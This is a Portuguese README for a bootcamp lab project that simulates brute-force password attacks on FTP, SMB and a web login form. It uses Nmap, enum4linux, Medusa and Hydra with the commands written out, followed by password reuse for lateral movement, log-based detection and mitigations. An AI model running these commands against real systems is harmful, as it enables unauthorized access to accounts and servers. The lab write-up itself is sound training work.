# Simulando-um-BruteForce
realizando o projeto de simulação de brute force usando KaliLinux e Medusa.


 # Ataque de Força Bruta com Medusa e Kali Linux

> Projeto prático de auditoria de segurança
>  Desafio de Projeto DIO.
> Simulação de ataques de força bruta em FTP, formulário Web e SMB, com análise de detecção e mitigação.


## Objetivo

Este projeto demonstra, na prática, como funciona um ataque de força bruta e como se defender dele. Usando o Kali Linux e a ferramenta Medusa em um ambiente controlado, simulei tentativas de quebra de senha em três serviços comuns  **FTP, um formulário web de login e SMB**  para entender o passo a passo de um atacante e, a partir daí, propor medidas de mitigação.

Mais do que "invadir", meu foco foi enxergar o outro lado: que rastros esse ataque deixa nos logs e o que uma empresa precisa fazer para não ser uma vítima fácil.


##  Ambiente Utilizado

Como eu não pude usar o VirtualBox, adaptei o desafio e utilizei um "simulador de laboratório de pentest offline", que reproduz uma rede e os serviços vulneráveis sem tocar em nenhuma rede real. A estrutura foi:

| Item | Valor |
|------|-------|
| Rede do laboratório | `192.168.56.0/24` |
| Máquina atacante (Kali) | `192.168.56.10` |
| Ferramentas | Nmap, theHarvester, enum4linux, Nikto, CeWL, Medusa, Hydra |

Alvos da rede:

| IP | Host | SO | Portas abertas |
|----|------|----|----|
| 192.168.56.1 | gateway | Linux | 53, 80 |
| 192.168.56.101 | appserver01 | Linux | 21, 22, 80, 139, 445 |
| 192.168.56.102 | WIN-DC01 | Windows | 135, 139, 445, 3389, 5985 |
| 192.168.56.103 | webserver | Linux | 22, 80, 443, 8080 |
| 192.168.56.104 | dbserver | Linux | 22, 3306, 5432 |

---

# Metodologia

Segui a cadeia clássica de um ataque, do reconhecimento até depois da invasão conforme fui aprendendo com o bootcamp:

**Reconhecimento → Varredura → Enumeração → Força Bruta → Validação → Pós-exploração**

A força bruta não acontece sozinha: antes dela, é preciso descobrir *quem* atacar, *qual serviço* está aberto e *quais usuários* existem. Só então o Medusa entra em cena.


# Reconhecimento, Varredura e Enumeração

1. Reconhecimento (OSINT): levantei e-mails e subdomínios do alvo, que viram minha lista de usuários:

​```bash
theHarvester -d planaltolab.com -b all
​```
Os nomes antes do `@` (gerson, suporte, administrator, msfadmin...) formaram a base da minha `users.txt`.

2. Varredura (Nmap): primeiro descobri os hosts vivos, depois os serviços:

​bash
nmap -sn 192.168.56.0/24          # descobre hosts vivos (ping scan, sem portas)
nmap -sV 192.168.56.101           # detecta os serviços e versões das portas abertas
nmap --script vuln 192.168.56.101 # procura vulnerabilidades conhecidas
​```
Aqui está a diferença-chave: o `-sn` só responde "a máquina está ativa?". O `-sV` responde "quais serviços estão rodando?". A força bruta precisa do segundo, porque ela ataca um serviço, não uma máquina.

O scan revelou no `appserver01`: FTP (21), SSH (22), HTTP (80) e SMB (139/445) — e apontou o FTP (vsftpd) como vulnerável.

3. Enumeração (enum4linux): listei os usuários válidos do SMB:

​bash
enum4linux 192.168.56.101

Retornou os usuários `administrator`, `suporte`, `gerson` e `svc_backup`. Essa é a "enumeração de usuários" que fortalece o ataque: já sei contra quais nomes testar senhas.

![Varredura Nmap](images/01-nmap-scan.png)
![Enumeração de usuários](images/02-enum4linux-usuarios.png)

# Ataques de Força Bruta com Medusa

As wordlists usadas foram:
- **`users.txt`** → root, admin, msfadmin, gerson, administrador, gabriel
- **`wordlist.txt`** → admin, root, password, 123456, letmein, msfadmin, toor, qwerty

# FTP (porta 21)

​bash
medusa -h 192.168.56.101 -U users.txt -P wordlist.txt -M ftp -f
​
Resultado:
​
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
​
 Credencial encontrada: msfadmin : msfadmin

> O parâmetro `-f` manda o Medusa parar na primeira senha válida e por isso ele encerrou assim que achou.

![Força bruta FTP com Medusa](images/03-medusa-ftp.png)

# SMB (porta 445)

​bash
medusa -h 192.168.56.102 -u administrator -P wordlist.txt -M smbnt
​
Resultado:
​
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: administrator Password: password [SUCCESS]
​```
 Credencial encontrada:`administrator : password`

aqui eu não usei o `-f`. O Medusa achou a senha na 3ª tentativa, mas **continuou testando as 5 restantes** até o fim da lista. Comparando com o FTP.

![Força bruta SMB com Medusa](images/04-medusa-smb.png)

# Formulário Web de Login (no lugar do DVWA)

Para o cenário web, montei uma wordlist a partir das próprias palavras do site e ataquei o formulário de login. Formulários HTTP se atacam melhor com o Hydra, que tem um módulo próprio para POST:

​bash
cewl http://192.168.56.103 > custom.txt
hydra -l admin -P custom.txt 192.168.56.103 http-post-form "/login.php:user=^USER^&pass=^PASS^:Invalid"
​
Resultado:
​
[80][http-post-form] host: 192.168.56.103   login: admin   password: planalto
​![Força bruta no login web com Hydra](images/05-hydra-web.png)

# Validação de Acesso

Uma credencial só vale se funcionar de verdade. Testei o acesso SSH com a senha quebrada:

​bash
ssh msfadmin@192.168.56.101
​
E entrei no servidor como msfadmin confirmando que o ataque teve sucesso real, e não só um "achou na lista".


# Pós-exploração (o reúso de senha)

Já dentro do servidor, encontrei o arquivo de configuração da aplicação:

​bash
cat /var/www/config.php

​php
$db_host='192.168.56.104';
$db_user='root';
$db_pass='toor';  // senha reutilizada -> abre o dbserver!
​
A mesma senha dava acesso ao banco de dados em outra máquina (`192.168.56.104`). Ou seja: quebrar uma senha fraca permitiu pular para outro sistema. É o motivo pelo qual reutilizar senhas entre serviços é tão perigoso.

# Medidas de Mitigação

Cada defesa abaixo ataca diretamente um ponto que vi funcionar no laboratório:

1. **Política de senhas fortes**: o Medusa só venceu porque `msfadmin`, `password` e `toor` eram senhas óbvias. Exigir senhas longas (mínimo de ~12–15 caracteres), com maiúsculas, minúsculas, números e símbolos, e proibir nome da empresa, nome próprio ou dados pessoais, derruba a wordlist na origem. Frases longas ("passphrases") são uma ótima opção.

2. **Limite de tentativas (rate limiting + account lockout)** : a força bruta depende de muitas tentativas rápida. Bloquear a conta ou o IP após X falhas seguidas, ou impor atraso entre tentativas, quebra essa estratégia. Em Linux, a ferramenta fail2ban lê o log de autenticação e bane automaticamente o IP que falha demais.

3. **Reduzir a superfície de exposição** : o Nikto encontrou um diretório `/backup/` com um `.sql` sensível exposto na web. Arquivos sensíveis nunca devem ficar em pastas públicas, e serviços desnecessários não devem ficar abertos na internet. Firewall e acesso interno via VPN ajudam.

4. **Princípio do menor privilégio** : cada usuário deve ter só o acesso que precisa. No lab, quando tentei ler o `/etc/shadow`, recebi *"Permission denied"*, porque só o root pode — exatamente o comportamento correto.

5. **Autenticação de dois fatores (2FA/MFA)** : a última linha de defesa. Mesmo que o atacante acerte a senha (como `administrator:password` no SMB), sem o segundo fator (código no celular/app) ele não entra. A senha vira só metade da chave.

---

# Detecção e Evidências

Do lado da vítima, o ataque deixa rastro. O log de autenticação mostrou a assinatura clássica:

​bash
cat /var/log/auth.log

Failed password for msfadmin from 192.168.56.10 ...
Failed password for msfadmin from 192.168.56.10 ...
... (várias falhas seguidas) ...
Accepted password for msfadmin from 192.168.56.10 ...
​```
Muitas falhas seguidas, do mesmo IP, terminando em um sucesso é assim que um ataque de força bruta é identificado, e é justamente esse padrão que alimenta defesas automáticas como o fail2ban.

![Evidência no auth.log](images/06-authlog-evidencia.png)

# Aprendizados e Reflexões

Com este projeto, aprendi na prática o quão fácil é obter acesso a um sistema quando
ele combina senhas fracas com serviços expostos na internet. Bastou isso para que um
atacante conseguisse entrar e chegar a informações sensíveis de uma empresa, dados
que, além do prejuízo direto, podem alimentar golpes maiores, como campanhas de phishing.

Também me impressionou a maturidade das ferramentas: com o Medusa, é possível testar
dezenas de senhas automaticamente em segundos, forçando o acesso. E vi, na etapa de
pós-exploração, algo que me marcou uma única senha fraca, reutilizada em outro sistema,
foi suficiente para comprometer um segundo servidor. Numa rede corporativa real, uma
brecha dessas pode escalar rápido, causar vazamento de dados e até inviabilizar uma
organização, colocando clientes e pessoas em risco.

Por isso, a defesa não pode ser estática. Manter firewalls, proxies e políticas sempre
atualizados e realizar pentests periódicos é essencial: à medida que os atacantes
(red team) evoluem, a defesa (blue team) precisa evoluir junto. No fim, este módulo
reforçou algo simples e poderoso — o cuidado ao criar e guardar nossas senhas é a
primeira linha de proteção de qualquer organização.


##  Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
